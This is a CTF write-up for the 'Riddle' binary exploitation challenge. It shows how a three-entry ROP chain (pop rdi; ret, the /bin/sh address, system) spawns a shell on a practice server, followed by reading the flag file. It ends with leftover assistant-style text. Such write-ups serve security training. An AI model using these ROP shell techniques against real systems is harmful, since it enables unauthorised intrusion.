# SADC NextGenCyber CTF 2025 - Binary Exploitation Challenge Write-Up

## Introduction

This write-up details my approach to solving the **Binary Exploitation** challenge, titled **"Riddle"**, from the **SADC NextGenCyber CTF 2025**. The CTF is the 3rd Annual Next Generation Cybersecurity Hackathon and took place from **November 3–7, 2025**. This specific challenge was worth **300 points** and required using Return-Oriented Programming (ROP) techniques to exploit a binary and retrieve the flag.

The objective of the challenge was to craft an ROP chain to exploit a simulated binary system. Here’s a walkthrough of how I approached and solved the problem.

---

## Challenge Overview

### Details:
- **Category:** Binary Exploitation
- **Challenge Name:** Riddle
- **Points:** 300
- **Description:** "Crack this Enigma, where hidden gadgets hold the key to unlocking the secrets of this intricate binary puzzle."
- **Deployment Endpoint:** `nc 109.205.181.210 19906`
- **Flag Format:** `SADC{...}`

Upon connecting to the provided service using `nc`, a menu-based system was presented, allowing the construction of an ROP chain in an interactive environment.

---

## Tools and Environment Setup

### Tools Used:
- **Operating System:** Kali Linux
- **Binary Analysis Tools:**
  - `pwndbg` for debugging and exploring register states.
  - `ROPgadget` to locate usable gadgets.
  - Python `pwn` library to construct and test payloads.
  
### Deployment:
The service was hosted at `109.205.181.210` on port `19906`, accessible via netcat.

---

## Walkthrough

### Step 1: Connecting to the Service
To begin, I connected to the remote service using:
```bash
nc 109.205.181.210 19906
```

Upon connection, the system displayed a menu for crafting an ROP chain:
```plaintext

/bin/sh stored on 0x404070

[Menu Options]
1. Add a hexadecimal value
2. Add the address for "pop rdi; ret"
3. Add the address for the "system" function
8. Display the menu (current option)
9. Display the contents of the ROP arena
0. Execute the ROP payload
```

### Step 2: Analyzing the Objective
The goal of the challenge was clear: craft a valid ROP chain to call the `system()` function with the argument `"/bin/sh"`. This would spawn a shell, fulfilling the requirements to obtain the flag.

#### Key Elements:
- **Address of "/bin/sh":** 0x404070
- **Gadget Address:** `pop rdi; ret` (used to control the `rdi` register—the first argument for `system` in x86_64).
- **`system()` Function:** This function is used to execute shell commands.

### Step 3: Crafting the ROP Chain
The process of building the ROP chain involved:
1. Adding the address of the `pop rdi; ret` gadget to load the value of `rdi` (the first argument for `system()`).
2. Adding the address of `"/bin/sh"` at `0x404070` as the argument for `rdi`.
3. Adding the address of the `system()` function to execute the shell call.

Here’s the interaction:
```plaintext
> 2
"pop rdi; ret" is appended
> 1
Enter Hex Value: 0x404070
0x0000000000404070 is appended
> 3
"system" is appended
> 9
     rop_arena
+--------------------+
| pop rdi; ret       |<- rop start
+--------------------+
| 0x0000000000404070 |
+--------------------+
| system             |
+--------------------+
> 0
```

### Step 4: Execution
Finally, upon selecting option `0` (“Execute the ROP payload”), the crafted ROP chain was executed. This triggered the `system("/bin/sh")` call, spawning an interactive shell.

---

## Flag Retrieval

Once the shell was spawned, I executed commands to investigate the server and locate the flag file:
```bash
ls
cat flag.txt
```

The contents of `flag.txt` revealed the flag:
```plaintext
SADC{3nigm4_b1n4ry_3xpl01t}
```

---

## Lessons Learned

1. **ROP Chain Construction:**
   - This challenge reinforced my understanding of crafting ROP chains by exploiting vulnerable binaries and chaining gadgets.
   - Using a systematic approach to control program flow and achieve desired outcomes is critical in binary exploitation.

2. **Binary Debugging Tools:**
   - Tools like `pwndbg` and `ROPgadget` are critical for identifying key gadgets and analyzing vulnerable binaries.
   - Understanding the structure of binaries (e.g., memory layout, calling conventions) is essential to solving challenges like this.

3. **Practical Application:**
   - The challenge simulated a real-world scenario of exploiting a vulnerable binary—an essential skill in penetration testing and cyber defense.

---

## Acknowledgments

I want to thank the **SADC NextGenCyberCTF 2025** organizers for creating intriguing and educational challenges like this one. Each challenge provided an excellent opportunity to learn and apply cybersecurity principles.

Looking forward to participating in more CTF competitions in the future!

---

This write-up, paired with screenshots of your interactions with the remote service, will serve as a great documentation of your skills and approach. Let me know if you’d like step-by-step guidance for uploading screenshots or refining any sections!
